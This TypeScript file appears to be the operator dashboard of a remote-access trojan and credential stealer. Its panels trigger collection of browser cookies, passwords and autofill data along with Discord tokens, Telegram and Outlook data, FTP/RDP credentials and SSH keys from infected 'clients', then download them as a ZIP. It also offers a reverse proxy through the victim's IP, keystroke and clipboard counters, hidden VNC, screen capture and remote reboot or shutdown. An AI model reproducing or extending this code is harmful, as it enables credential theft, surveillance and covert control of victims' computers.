  return `<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 256 256" width="22" height="22" aria-hidden="true">
    <defs>
      <linearGradient id="tcEdA${id}" x1="63.3" y1="84" x2="241.7" y2="84" gradientTransform="matrix(1 0 0 -1 0 266)" gradientUnits="userSpaceOnUse">
        <stop offset="0" stop-color="#0c59a4"/><stop offset="1" stop-color="#114a8b"/>
      </linearGradient>
      <radialGradient id="tcEdB${id}" cx="161.8" cy="68.9" r="95.4" gradientTransform="matrix(1 0 0 -.95 0 248.8)" gradientUnits="userSpaceOnUse">
        <stop offset=".7" stop-opacity="0"/><stop offset=".9" stop-opacity=".5"/><stop offset="1"/>
      </radialGradient>
      <linearGradient id="tcEdC${id}" x1="157.3" y1="161.4" x2="46" y2="40.1" gradientTransform="matrix(1 0 0 -1 0 266)" gradientUnits="userSpaceOnUse">
        <stop offset="0" stop-color="#1b9de2"/><stop offset=".2" stop-color="#1595df"/><stop offset=".7" stop-color="#0680d7"/><stop offset="1" stop-color="#0078d4"/>
      </linearGradient>
      <radialGradient id="tcEdD${id}" cx="-340.3" cy="63" r="143.2" gradientTransform="matrix(.15 -.99 -.8 -.12 176.6 -125.4)" gradientUnits="userSpaceOnUse">
        <stop offset=".8" stop-opacity="0"/><stop offset=".9" stop-opacity=".5"/><stop offset="1"/>
      </radialGradient>
      <radialGradient id="tcEdE${id}" cx="113.4" cy="570.2" r="202.4" gradientTransform="matrix(-.04 1 2.13 .08 -1179.5 -106.7)" gradientUnits="userSpaceOnUse">
        <stop offset="0" stop-color="#35c1f1"/><stop offset=".1" stop-color="#34c1ed"/><stop offset=".2" stop-color="#2fc2df"/><stop offset=".3" stop-color="#2bc3d2"/><stop offset=".7" stop-color="#36c752"/>
      </radialGradient>
      <radialGradient id="tcEdF${id}" cx="376.5" cy="568" r="97.3" gradientTransform="matrix(.28 .96 .78 -.23 -303.8 -148.5)" gradientUnits="userSpaceOnUse">
        <stop offset="0" stop-color="#66eb6e"/><stop offset="1" stop-color="#66eb6e" stop-opacity="0"/>
      </radialGradient>
    </defs>
    <g transform="translate(-4.6 -5)">
      <path d="M235.7 195.5a93.7 93.7 0 0 1-10.6 4.7 101.9 101.9 0 0 1-35.9 6.4c-47.3 0-88.5-32.5-88.5-74.3a31.5 31.5 0 0 1 16.4-27.3c-42.8 1.8-53.8 46.4-53.8 72.5 0 74 68.1 81.4 82.8 81.4 7.9 0 19.8-2.3 27-4.6l1.3-.4a128.3 128.3 0 0 0 66.6-52.8 4 4 0 0 0-5.3-5.6Z" fill="url(#tcEdA${id})"/>
      <path d="M235.7 195.5a93.7 93.7 0 0 1-10.6 4.7 101.9 101.9 0 0 1-35.9 6.4c-47.3 0-88.5-32.5-88.5-74.3a31.5 31.5 0 0 1 16.4-27.3c-42.8 1.8-53.8 46.4-53.8 72.5 0 74 68.1 81.4 82.8 81.4 7.9 0 19.8-2.3 27-4.6l1.3-.4a128.3 128.3 0 0 0 66.6-52.8 4 4 0 0 0-5.3-5.6Z" fill="url(#tcEdB${id})" opacity=".35"/>
      <path d="M110.3 246.3A79.2 79.2 0 0 1 87.6 225a80.7 80.7 0 0 1 29.5-120c3.2-1.5 8.5-4.1 15.6-4a32.4 32.4 0 0 1 25.7 13 31.9 31.9 0 0 1 6.3 18.7c0-.2 24.5-79.6-80-79.6-43.9 0-80 41.6-80 78.2a130.2 130.2 0 0 0 12.1 56 128 128 0 0 0 156.4 67 75.5 75.5 0 0 1-62.8-8Z" fill="url(#tcEdC${id})"/>
      <path d="M110.3 246.3A79.2 79.2 0 0 1 87.6 225a80.7 80.7 0 0 1 29.5-120c3.2-1.5 8.5-4.1 15.6-4a32.4 32.4 0 0 1 25.7 13 31.9 31.9 0 0 1 6.3 18.7c0-.2 24.5-79.6-80-79.6-43.9 0-80 41.6-80 78.2a130.2 130.2 0 0 0 156.4 67 75.5 75.5 0 0 1-62.8-8Z" fill="url(#tcEdD${id})" opacity=".41"/>
      <path d="M157 153.8c-.9 1-3.4 2.5-3.4 5.6 0 2.6 1.7 5.2 4.8 7.3 14.3 10 41.4 8.6 41.5 8.6a59.6 59.6 0 0 0 30.3-8.3 61.4 61.4 0 0 0 30.4-52.9c.3-22.4-8-37.3-11.3-43.9C228 28.8 182.3 5 132.6 5a128 128 0 0 0-128 126.2c.5-36.5 36.8-66 80-66 3.5 0 23.5.3 42 10a72.6 72.6 0 0 1 30.9 29.3c6.1 10.6 7.2 24.1 7.2 29.5s-2.7 13.3-7.8 19.9Z" fill="url(#tcEdE${id})"/>
      <path d="M157 153.8c-.9 1-3.4 2.5-3.4 5.6 0 2.6 1.7 5.2 4.8 7.3 14.3 10 41.4 8.6 41.5 8.6a59.6 59.6 0 0 0 30.3-8.3 61.4 61.4 0 0 0 30.4-52.9c.3-22.4-8-37.3-11.3-43.9C228 28.8 182.3 5 132.6 5a128 128 0 0 0-128 126.2c.5-36.5 36.8-66 80-66 3.5 0 23.5.3 42 10a72.6 72.6 0 0 1 30.9 29.3c6.1 10.6 7.2 24.1 7.2 29.5s-2.7 13.3-7.8 19.9Z" fill="url(#tcEdF${id})"/>
    </g>
  </svg>`;
}

function browserBrandIcon(name: string): { html: string; cls: string } {
  const n = name.toLowerCase();
  if (n.includes("edge")) {
    return { html: iconSvgEdge(), cls: "chrome-browser-row__ico chrome-browser-row__ico--edge" };
  }
  if (n.includes("chrome")) {
    return { html: iconSvgChrome(), cls: "chrome-browser-row__ico chrome-browser-row__ico--chrome" };
  }
  const initials = esc(name).slice(0, 2).toUpperCase();
  return {
    html: initials,
    cls: "chrome-browser-row__ico chrome-browser-row__ico--fallback",
  };
}

function renderChrome(): void {
  const panel = $("chrome-panel");
  if (!selectedId) {
    panel.innerHTML = `<div class="empty">Select a client.</div>`;
    return;
  }

  const snap = chromeSnapshot;
  const stats = snap?.stats;
  const updated = snap?.updatedAt ? new Date(snap.updatedAt).toLocaleString() : "—";
  const profiles = snap?.profiles ?? [];
  const n = (v: number | undefined) => (v == null ? 0 : v);

  const collectLabel = chromeLoading ? "Collecting…" : "Collect browsers";
  const downloadDisabled = !snap || chromeDownloading || chromeLoading;
  const downloadLabel = chromeDownloading ? "Packing…" : "Download ZIP";

  const appsFp = (snap?.apps ?? [])
    .map((a) => `${a.id}:${a.files}:${a.bytes}:${a.uploaded ? 1 : 0}`)
    .join(",");
  const uiFp = [
    snap?.updatedAt ?? 0,
    chromeLoading ? 1 : 0,
    chromeDownloading ? 1 : 0,
    n(stats?.cookies),
    n(stats?.passwords),
    snap?.browsers?.length ?? 0,
    appsFp,
    snap?.error ?? "",
  ].join("|");
  // Skip full rebuild when only heartbeat polled the same snapshot (keeps button state stable)
  if (
    uiFp === chromeUiFp &&
    panel.querySelector(".chrome-panel") &&
    !chromeLoading &&
    !chromeDownloading
  ) {
    const meta = panel.querySelector(".chrome-bar .tc-tasks__meta");
    if (meta) meta.textContent = `Updated: ${updated}`;
    return;
  }
  chromeUiFp = uiFp;

  let body = "";
  if (!snap) {
    body = `<div class="chrome-empty">
      <div class="chrome-empty__mark">◉</div>
      <div class="chrome-empty__title">${chromeLoading ? "Collecting…" : "No browser export yet"}</div>
      <p class="muted">${
        chromeLoading
          ? "Killing browsers/Telegram/Discord/Outlook, packing Browser/Profile + clients/ (FTP, RDP…)."
          : "Collect browsers, Telegram, Discord, Outlook, FTP, RDP and SSH keys — one ZIP under clients/."
      }</p>
    </div>`;
  } else {
    const err = snap.error ? `<div class="term-err chrome-err">${esc(snap.error)}</div>` : "";
    const browserList = snap.browsers ?? [];
    const browserRows = browserList
      .map((b) => {
        const ico = browserBrandIcon(b.name);
        return `<div class="chrome-browser-row" title="${esc(b.name)}">
          <div class="chrome-browser-row__left">
            <div class="${ico.cls}" aria-hidden="true">${ico.html}</div>
            <div class="chrome-browser-row__name">${esc(b.name)}</div>
          </div>
          <div class="chrome-browser-row__cells">
            <span><b>${b.profiles}</b> prof</span>
            <span><b>${b.cookies}</b> cookies</span>
            <span><b>${b.passwords}</b> pwd</span>
            <span><b>${b.autofill}</b> autofill</span>
          </div>
        </div>`;
      })
      .join("");
    // Prefer Browser/Profile keys; fall back to bare profile names
    const profileLabels = profiles.length
      ? profiles
      : browserList.flatMap((b) =>
          b.profiles > 0 ? [`${b.name}`] : []
        );
    const profileChips = profileLabels
      .map((p) => `<span class="chrome-chip">${esc(p)}</span>`)
      .join("");
    const appList = (snap.apps ?? []).filter((a) => a.found);
    const appTiles = appList
      .map((a) => {
        const label = a.name || a.id;
        const size =
          a.bytes > 0
            ? a.bytes >= 1024 * 1024
              ? `${(a.bytes / (1024 * 1024)).toFixed(1)} MB`
              : `${Math.max(1, Math.round(a.bytes / 1024))} KB`
            : "";
        const meta = [
          a.files > 0 ? `${a.files} files` : "",
          size,
          a.uploaded ? "in ZIP" : a.error ? "error" : "pending",
        ]
          .filter(Boolean)
          .join(" · ");
        const markClass =
          a.id === "discord"
            ? "chrome-app__mark chrome-app__mark--discord"
            : a.id === "telegram"
              ? "chrome-app__mark chrome-app__mark--telegram"
              : a.id === "outlook"
                ? "chrome-app__mark chrome-app__mark--outlook"
                : a.id === "ftp"
                  ? "chrome-app__mark chrome-app__mark--ftp"
                  : a.id === "rdp"
                    ? "chrome-app__mark chrome-app__mark--rdp"
                    : a.id === "ssh"
                      ? "chrome-app__mark chrome-app__mark--ssh"
                      : "chrome-app__mark";
        const markInner =
          a.id === "telegram"
            ? `<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 24 24" width="22" height="22" aria-hidden="true"><path fill="white" d="M11.944 0A12 12 0 0 0 0 12a12 12 0 0 0 12 12 12 12 0 0 0 12-12A12 12 0 0 0 12 0a12 12 0 0 0-.056 0zm4.962 7.224c.1-.002.321.023.465.14a.506.506 0 0 1 .171.325c.016.093.036.306.02.472-.18 1.898-.962 6.502-1.36 8.627-.168.9-.499 1.201-.82 1.23-.696.065-1.225-.46-1.9-.902-1.056-.693-1.653-1.124-2.678-1.8-1.185-.78-.417-1.21.258-1.91.177-.184 3.247-2.977 3.307-3.23.007-.032.014-.15-.056-.212s-.174-.041-.249-.024c-.106.024-1.793 1.14-5.061 3.345-.48.33-.913.49-1.302.48-.428-.008-1.252-.241-1.865-.44-.752-.245-1.349-.374-1.297-.789.027-.216.325-.437.893-.663 3.498-1.524 5.83-2.529 6.998-3.014 3.332-1.386 4.025-1.627 4.476-1.635z"/></svg>`
            : a.id === "discord"
              ? `<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 24 24" width="22" height="22" aria-hidden="true"><path fill="white" d="M20.317 4.37a19.791 19.791 0 0 0-4.885-1.515a.074.074 0 0 0-.079.037c-.21.375-.444.864-.608 1.25a18.27 18.27 0 0 0-5.487 0a12.64 12.64 0 0 0-.617-1.25a.077.077 0 0 0-.079-.037A19.736 19.736 0 0 0 3.677 4.37a.07.07 0 0 0-.032.027C.533 9.046-.32 13.58.099 18.057a.082.082 0 0 0 .031.057a19.9 19.9 0 0 0 5.993 3.03a.078.078 0 0 0 .084-.028c.462-.63.874-1.295 1.226-1.994a.076.076 0 0 0-.041-.106a13.107 13.107 0 0 1-1.872-.892a.077.077 0 0 1-.008-.128c.126-.094.252-.192.372-.291a.074.074 0 0 1 .08-.01c3.928 1.793 8.18 1.793 12.062 0a.074.074 0 0 1 .08.01c.12.099.245.197.372.291a.077.077 0 0 1-.006.128a13.108 13.108 0 0 1-1.873.892a.077.077 0 0 0-.041.106c.352.699.764 1.364 1.226 1.994a.078.078 0 0 0 .084.028a19.903 19.903 0 0 0 5.993-3.03a.077.077 0 0 0 .031-.057c.5-5.177-.838-9.674-3.549-13.66a.061.061 0 0 0-.031-.027zM8.02 15.33c-1.183 0-2.157-1.085-2.157-2.419c0-1.333.956-2.419 2.157-2.419c1.21 0 2.176 1.096 2.157 2.42c0 1.333-.956 2.418-2.157 2.418zm7.975 0c-1.183 0-2.157-1.085-2.157-2.419c0-1.333.955-2.419 2.157-2.419c1.21 0 2.176 1.096 2.157 2.42c0 1.333-.946 2.418-2.157 2.418z"/></svg>`
              : a.id === "outlook"
                ? `<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 24 24" width="22" height="22" aria-hidden="true"><path fill="white" d="M24 7.387v10.478c0 .23-.08.424-.238.576a.79.79 0 0 1-.578.232h-8.254v-6.37l1.332 1.002a.55.55 0 0 0 .325.1.52.52 0 0 0 .328-.106l6.887-5.238a.2.2 0 0 0 .074-.076.194.194 0 0 0-.01-.2.2.2 0 0 0-.172-.1h-.01zm-9.07-1.52h8.832c.12 0 .223.027.31.08a.35.35 0 0 1 .10.1l.018.03-7.36 5.59-1.9-1.43zm-1.78.233v12.78H.812A.81.81 0 0 1 0 18.08V5.92c0-.23.08-.424.238-.576A.79.79 0 0 1 .812 5.11h12.34c.1 0 .19.02.268.058l-.27.232zm-1.15 11.55V6.72L4.99 12.05l6.01 5.6zm-8.45.92 6.22-5.79-6.22-4.7v10.49z"/></svg>`
                : a.id === "ftp"
                  ? `<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 24 24" width="22" height="22" aria-hidden="true"><path fill="white" d="M4 4h7l2 2h7a2 2 0 0 1 2 2v10a2 2 0 0 1-2 2H4a2 2 0 0 1-2-2V6a2 2 0 0 1 2-2zm0 4v10h16V8H4zm3 3h4v2H7v-2zm6 0h4v2h-4v-2zm-6 4h10v2H7v-2z"/></svg>`
                  : a.id === "rdp"
                    ? `<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 24 24" width="22" height="22" aria-hidden="true"><path fill="white" d="M21 14H3a1 1 0 0 1-1-1V4a1 1 0 0 1 1-1h18a1 1 0 0 1 1 1v9a1 1 0 0 1-1 1zM4 12h16V5H4v7zm4 5h8v2H8v-2zm-3 0h2v2H5v-2zm14 0h2v2h-2v-2z"/></svg>`
                    : a.id === "ssh"
                      ? `<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 24 24" width="22" height="22" aria-hidden="true"><path fill="white" d="M12.65 10A5.99 5.99 0 0 0 7 6c-3.31 0-6 2.69-6 6s2.69 6 6 6a5.99 5.99 0 0 0 5.65-4H17v4h4v-4h2v-4H12.65zM7 14c-1.1 0-2-.9-2-2s.9-2 2-2 2 .9 2 2-.9 2-2 2z"/></svg>`
                      : esc(label).slice(0, 2).toUpperCase();
        const countWord =
          a.id === "discord"
            ? "token"
            : a.id === "outlook"
              ? "account"
              : a.id === "ftp"
                ? "cred"
                : a.id === "rdp"
                  ? "session"
                  : a.id === "ssh"
                    ? "key"
                    : "file";
        const metaLabel =
          a.id === "discord" || a.id === "outlook" || a.id === "ftp" || a.id === "rdp" || a.id === "ssh"
            ? [
                a.files > 0
                  ? `${a.files} ${countWord}${a.files > 1 ? (a.id === "ftp" ? "s" : "s") : ""}`
                  : "",
                size,
                a.uploaded ? "in ZIP" : a.error ? "error" : "pending",
              ]
                .filter(Boolean)
                .join(" · ")
            : meta;
        return `<div class="chrome-app" data-tip="${esc(label)}" title="${esc(label)}">
          <div class="${markClass}" aria-hidden="true">${markInner}</div>
          <div class="chrome-app__body">
            <div class="chrome-app__name">${esc(label)}</div>
            <div class="chrome-app__meta">${esc(metaLabel || "client app")}</div>
          </div>
          <div class="chrome-app__tip" role="tooltip">${esc(label)}</div>
        </div>`;
      })
      .join("");
    const totalItems =
      n(stats?.cookies) + n(stats?.passwords) + n(stats?.autofill) + n(stats?.tokens) + n(stats?.cards);

    body = `
      <section class="stats stats--5 chrome-stats">
        <div class="stat"><span class="stat__n">${n(stats?.browsers) || browserList.length}</span><span class="stat__l">browsers</span></div>
        <div class="stat"><span class="stat__n">${n(stats?.profiles) || profiles.length}</span><span class="stat__l">profiles</span></div>
        <div class="stat stat--green"><span class="stat__n">${n(stats?.cookies)}</span><span class="stat__l">cookies</span></div>
        <div class="stat"><span class="stat__n">${n(stats?.passwords)}</span><span class="stat__l">passwords</span></div>
        <div class="stat stat--amber"><span class="stat__n">${n(stats?.autofill)}</span><span class="stat__l">autofill</span></div>
      </section>
      ${
        browserRows
          ? `<div class="chrome-browsers box">
              <div class="chrome-browsers__list">${browserRows}</div>
            </div>`
          : ""
      }
      ${
        appTiles
          ? `<div class="chrome-apps">
              <div class="chrome-apps__label">Clients</div>
              <div class="chrome-apps__list">${appTiles}</div>
            </div>`
          : ""
      }
      ${
        profileChips
          ? `<div class="chrome-profiles"><div class="chrome-profiles__list">${profileChips}</div></div>`
          : ""
      }
      ${err}
      <div class="chrome-dl">
        <div class="chrome-dl__badge chrome-dl__badge--folder" aria-hidden="true">📁</div>
        <div class="chrome-dl__body">
          <div class="chrome-dl__title">Download export</div>
          <p class="chrome-dl__meta">${totalItems > 0 ? `${totalItems.toLocaleString()} items` : "Ready"}${
            appList.length ? ` · ${appList.length} client app${appList.length > 1 ? "s" : ""}` : ""
          }${
            n(stats?.passwordsV20) > 0 ? ` · ${n(stats?.passwordsV20)} v20 locked` : ""
          }</p>
        </div>
        <button type="button" class="btn btn--run chrome-dl__btn" id="chrome-download" ${downloadDisabled ? "disabled" : ""}>
          ${downloadLabel}
        </button>
      </div>
    `;
  }

  panel.innerHTML = `<div class="chrome-panel">
    <div class="tc-tasks__bar chrome-bar">
      <button type="button" class="btn btn--run btn--sm" id="chrome-collect" ${chromeLoading ? "disabled" : ""}>${collectLabel}</button>
      <span class="tc-tasks__meta">Updated: ${esc(updated)}</span>
    </div>
    ${body}
  </div>`;

  $("chrome-collect")?.addEventListener("click", () => void collectChrome());
  $("chrome-download")?.addEventListener("click", () => void downloadChromeZip());
}

async function loadChromeSnapshot(clientId: string, rerender: boolean): Promise<void> {
  try {
    const res = await fetch(`${API}/clients/${encodeURIComponent(clientId)}/chrome-setup`, {
      cache: "no-store",
    });
    if (res.status === 401) {
      location.reload();
      return;
    }
    if (!res.ok) return;
    const data = (await res.json()) as { snapshot: ChromeSnapshot | null };
    if (data.snapshot && data.snapshot.updatedAt >= chromeLastUpdatedAt) {
      const changed = data.snapshot.updatedAt !== chromeLastUpdatedAt || !chromeSnapshot;
      chromeSnapshot = data.snapshot;
      chromeLastUpdatedAt = data.snapshot.updatedAt;
      if (tabLive("chrome") && (rerender || changed)) renderChrome();
    }
  } catch {
    /* ignore */
  }
}

async function collectChrome(): Promise<void> {
  if (!selectedId || chromeLoading) return;
  chromeLoading = true;
  chromeUiFp = "";
  if (tabLive("chrome")) renderChrome();
  try {
    const res = await fetch(`${API}/clients/${encodeURIComponent(selectedId)}/chrome-setup/collect`, {
      method: "POST",
    });
    const data = (await res.json()) as { ok: boolean; command?: { id: string }; error?: string };
    if (!data.ok) throw new Error(data.error || `Server ${res.status}`);
    chromePendingCollect = data.command?.id ?? null;
    toast("Chrome collect queued", "info");
  } catch (err) {
    toast("Collect failed", "error", (err as Error).message);
    chromeLoading = false;
    if (tabLive("chrome")) renderChrome();
  }
}

async function downloadChromeZip(): Promise<void> {
  if (!selectedId || !chromeSnapshot || chromeDownloading) return;
  chromeDownloading = true;
  chromeUiFp = "";
  renderChrome();
  try {
    const res = await fetch(
      `${API}/clients/${encodeURIComponent(selectedId)}/chrome-setup/download`,
      { cache: "no-store" }
    );
    if (res.status === 401) {
      location.reload();
      return;
    }
    if (!res.ok) {
      let msg = `Server ${res.status}`;
      try {
        const j = (await res.json()) as { error?: string };
        if (j.error) msg = j.error;
      } catch {
        /* ignore */
      }
      throw new Error(msg);
    }
    const blob = await res.blob();
    const cd = res.headers.get("Content-Disposition") || "";
    const m = /filename="?([^";]+)"?/i.exec(cd);
    const name = m?.[1] || `chrome-${selectedId}.zip`;
    const url = URL.createObjectURL(blob);
    const a = document.createElement("a");
    a.href = url;
    a.download = name;
    document.body.appendChild(a);
    a.click();
    a.remove();
    URL.revokeObjectURL(url);
    toast("ZIP downloaded", "success", name);
  } catch (err) {
    toast("Download failed", "error", (err as Error).message);
  } finally {
    chromeDownloading = false;
    chromeUiFp = "";
    if (tabLive("chrome")) renderChrome();
  }
}

async function pollChromeCommands(): Promise<void> {
  if (!selectedId || !tabLive("chrome")) return;
  try {
    const res = await fetch(`${API}/clients/${encodeURIComponent(selectedId)}/commands`);
    if (!res.ok) return;
    const data = (await res.json()) as { commands: TcCommand[] };
    if (chromePendingCollect) {
      const hit = (data.commands ?? []).find((c) => c.id === chromePendingCollect);
      if (hit && (hit.status === "done" || hit.status === "failed")) {
        toast(hit.result || hit.status, hit.status === "done" ? "success" : "error");
        chromePendingCollect = null;
        chromeLoading = false;
        chromeUiFp = "";
        await loadChromeSnapshot(selectedId, true);
      }
    }
  } catch {
    /* ignore */
  }
}

async function loadProxySession(forceRender: boolean): Promise<void> {
  if (!selectedId) return;
  try {
    const res = await fetch(`${API}/clients/${encodeURIComponent(selectedId)}/proxy`, {
      cache: "no-store",
    });
    if (res.status === 401) {
      location.reload();
      return;
    }
    if (!res.ok) return;
    const data = (await res.json()) as { session: ProxySessionView | null };
    proxySession = data.session;
    const fp = proxySession
      ? `${proxySession.status}|${proxySession.proxyUrl}|${proxySession.exitIp}|${proxySession.error}|${proxySession.agentConnected}|${proxySession.streams}|${proxyBusy}`
      : "none";
    if (forceRender || fp !== proxyUiFp) {
      proxyUiFp = fp;
      if (tabLive("proxy")) renderProxy();
    }
  } catch {
    /* ignore */
  }
}

function renderProxy(): void {
  const panel = $("proxy-panel");
  if (!selectedId) {
    panel.innerHTML = `<div class="empty">Select a client.</div>`;
    return;
  }
  const s = proxySession;
  const status = s?.status || "idle";
  const ready = !!s?.ready;
  const err = s?.error ? `<div class="term-err" style="margin:12px 14px">${esc(s.error)}</div>` : "";
  const urlBlock = ready && s?.proxyUrl
    ? `<div class="chrome-dl" style="margin:14px">
        <div class="chrome-dl__badge">HTTP</div>
        <div class="chrome-dl__body">
          <div class="chrome-dl__title">Proxy ready (exit IP ${esc(s.exitIp || "…")})</div>
          <p class="chrome-dl__meta mono" id="proxy-url-text">${esc(s.proxyUrl)}</p>
          <p class="muted" style="margin-top:6px;font-size:.72rem">URL must be IP:18765 (not domain, not 8080) · Stop/Start after update</p>
        </div>
        <button type="button" class="btn btn--run chrome-dl__btn" id="proxy-copy">Copy</button>
      </div>
      <div class="tc-meta__block" style="margin:0 14px 14px">
        <div class="tc-meta__row"><span class="muted">Host</span><span>${esc(s.advertiseHost)}:${s.listenPort}</span></div>
        <div class="tc-meta__row"><span class="muted">User</span><span class="mono">${esc(s.username)}</span></div>
        <div class="tc-meta__row"><span class="muted">Pass</span><span class="mono">${esc(s.password)}</span></div>
        <div class="tc-meta__row"><span class="muted">Traffic</span><span>↑ ${fmtBytes(s.bytesUp)} · ↓ ${fmtBytes(s.bytesDown)} · ${s.streams} streams</span></div>
      </div>`
    : `<div class="chrome-empty">
        <div class="chrome-empty__mark">⇄</div>
        <div class="chrome-empty__title">${
          status === "waiting_agent"
            ? "Waiting for agent tunnel…"
            : status === "checking"
              ? "Checking proxy on server…"
              : status === "starting"
                ? "Starting…"
                : status === "error"
                  ? "Check failed"
                  : "Reverse proxy via client IP"
        }</div>
        <p class="muted">Start → agent tunnel → server checks exit IP + local CONNECT on :8080 → copy URL. Open ufw 8080/tcp.</p>
      </div>`;

  panel.innerHTML = `<div class="chrome-panel">
    <div class="tc-tasks__bar chrome-bar">
      <button type="button" class="btn btn--run btn--sm" id="proxy-start" ${proxyBusy || ready ? "disabled" : ""}>${
        proxyBusy ? "Working…" : "Start proxy"
      }</button>
      <button type="button" class="btn btn--ghost btn--sm" id="proxy-recheck" ${!s || proxyBusy ? "disabled" : ""}>Recheck</button>
      <button type="button" class="btn btn--ghost btn--sm" id="proxy-stop" ${!s || status === "idle" || status === "stopped" ? "disabled" : ""}>Stop</button>
      <span class="tc-tasks__meta">status: ${esc(status)}${s?.agentConnected ? " · tunnel up" : ""}</span>
    </div>
    ${err}
    ${urlBlock}
  </div>`;

  $("proxy-start")?.addEventListener("click", () => void startProxy());
  $("proxy-stop")?.addEventListener("click", () => void stopProxy());
  $("proxy-recheck")?.addEventListener("click", () => void recheckProxy());
  $("proxy-copy")?.addEventListener("click", async () => {
    if (!s?.proxyUrl) return;
    try {
      await navigator.clipboard.writeText(s.proxyUrl);
      toast("Proxy URL copied", "success");
    } catch {
      toast("Copy failed", "error");
    }
  });
}

function fmtBytes(n: number): string {
  if (n < 1024) return `${n} B`;
  if (n < 1024 * 1024) return `${(n / 1024).toFixed(1)} KB`;
  return `${(n / (1024 * 1024)).toFixed(1)} MB`;
}

async function startProxy(): Promise<void> {
  if (!selectedId || proxyBusy) return;
  proxyBusy = true;
  proxyUiFp = "";
  renderProxy();
  try {
    const res = await fetch(`${API}/clients/${encodeURIComponent(selectedId)}/proxy/start`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({}),
    });
    const data = (await res.json()) as { ok?: boolean; session?: ProxySessionView; error?: string };
    if (!data.ok) throw new Error(data.error || `Server ${res.status}`);
    proxySession = data.session ?? null;
    toast("Proxy starting — waiting for agent + healthcheck", "info");
  } catch (err) {
    toast("Proxy start failed", "error", (err as Error).message);
  } finally {
    proxyBusy = false;
    proxyUiFp = "";
    if (tabLive("proxy")) renderProxy();
  }
}

async function stopProxy(): Promise<void> {
  if (!selectedId || proxyBusy) return;
  proxyBusy = true;
  renderProxy();
  try {
    const res = await fetch(`${API}/clients/${encodeURIComponent(selectedId)}/proxy/stop`, {
      method: "POST",
    });
    const data = (await res.json()) as { ok?: boolean; error?: string };
    if (!data.ok) throw new Error(data.error || `Server ${res.status}`);
    proxySession = null;
    toast("Proxy stopped", "success");
  } catch (err) {
    toast("Stop failed", "error", (err as Error).message);
  } finally {
    proxyBusy = false;
    proxyUiFp = "";
    if (tabLive("proxy")) renderProxy();
  }
}

async function recheckProxy(): Promise<void> {
  if (!selectedId || proxyBusy) return;
  proxyBusy = true;
  renderProxy();
  try {
    const res = await fetch(`${API}/clients/${encodeURIComponent(selectedId)}/proxy/recheck`, {
      method: "POST",
    });
    const data = (await res.json()) as { ok?: boolean; session?: ProxySessionView; error?: string };
    if (!data.ok) throw new Error(data.error || `Server ${res.status}`);
    proxySession = data.session ?? null;
    toast(proxySession?.ready ? "Proxy OK" : "Recheck failed", proxySession?.ready ? "success" : "error", proxySession?.error);
  } catch (err) {
    toast("Recheck failed", "error", (err as Error).message);
  } finally {
    proxyBusy = false;
    proxyUiFp = "";
    if (tabLive("proxy")) renderProxy();
  }
}

async function boot(): Promise<void> {
  await loadClients();
  if (!selectedId) {
    if (!emptyShellDrawn) {
      renderShell();
      emptyShellDrawn = true;
    }
    return;
  }
  emptyShellDrawn = false;

  const c = selectedClient();
  if (c) {
    $("detail-title").textContent = clientLabel(c).toUpperCase();
    const ae = document.activeElement as HTMLElement | null;
    const typing =
      !!ae &&
      (ae.id === "term-input" ||
        ae.id === "proc-search" ||
        ae.id === "fm-path" ||
        ae.tagName === "INPUT" ||
        ae.tagName === "TEXTAREA" ||
        ae.tagName === "SELECT");
    if (!typing) patchSideMeta(c);
  }

  const jobs: Promise<void>[] = [];
  if (tabLive("keyboard")) jobs.push(loadEvents(selectedId));
  if (tabLive("files")) jobs.push(loadFsState(selectedId));
  if (tabLive("logs")) jobs.push(loadDevLogs(selectedId));
  if (tabLive("terminal")) jobs.push(pollTerminalResults());
  if (tabLive("tasks")) {
    jobs.push(loadProcesses(selectedId, false));
    jobs.push(pollTaskCommands());
  }
  if (tabLive("chrome")) {
    jobs.push(loadChromeSnapshot(selectedId, false));
    jobs.push(pollChromeCommands());
  }
  if (tabLive("proxy")) {
    jobs.push(loadProxySession(false));
  }
  if (tabLive("screen")) {
    jobs.push(
      (async () => {
        try {
          const res = await fetch(`${API}/clients/${encodeURIComponent(selectedId!)}/ss`, {
            cache: "no-store",
          });
          if (res.ok) {
            const data = (await res.json()) as { session: SsSessionView | null };
            ssSession = data.session;
            patchSsUi();
            if (ssSession?.active && !ssMediaWs) startSsMediaWs();
          }
        } catch {
          /* ignore */
        }
      })()
    );
  }
  if (tabLive("hvnc")) {
    jobs.push(
      (async () => {
        try {
          const res = await fetch(`${API}/clients/${encodeURIComponent(selectedId!)}/hvnc`, {
            cache: "no-store",
          });
          if (res.ok) {
            const data = (await res.json()) as { session: HvncSessionView | null };
            hvncSession = data.session;
            patchHvncUi();
            if (hvncSession?.active && !hvncMediaWs && !rdkViewer) void startHvncViewers();
          }
        } catch {
          /* ignore */
        }
      })()
    );
  }
  await Promise.all(jobs);
}

function patchSideMeta(c: TcClient): void {
  const fgEl = document.querySelector(".tc-meta__fg");
  if (fgEl) fgEl.textContent = (c.fgWindow || "").trim() || "—";
  document.querySelectorAll(".tc-meta__row").forEach((row) => {
    const label = row.querySelector(".muted")?.textContent?.trim();
    const val = row.querySelector("span:last-child");
    if (!val || !label) return;
    if (label === "Input") val.textContent = formatIdle(c.idleSec);
    if (label === "Uptime") val.textContent = formatUptime(c.uptimeSec);
  });
  const stats = document.querySelectorAll(".tc-meta__stat b");
  if (stats.length >= 4) {
    stats[0]!.textContent = String(c.keysLastHour ?? 0);
    stats[1]!.textContent = String(c.clipLastHour ?? 0);
    stats[2]!.textContent = String(c.cmdsLastHour ?? 0);
    stats[3]!.textContent = c.live ? "ON" : "OFF";
  }
  for (const id of ["btn-lock", "btn-logoff", "btn-sleep", "btn-abort", "btn-reboot", "btn-shutdown"]) {
    const btn = document.getElementById(id) as HTMLButtonElement | null;
    if (btn) btn.disabled = !c.live;
  }
}

document.addEventListener("fullscreenchange", () => {
  syncStageFullscreenClass();
});

boot();
setInterval(() => void boot(), 2500);
